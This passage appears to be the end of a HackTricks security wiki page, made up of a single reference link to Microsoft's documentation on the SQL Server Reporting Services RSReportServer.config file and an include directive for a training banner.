- [15] [Microsoft Learn - RSReportServer.config 構成ファイル](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
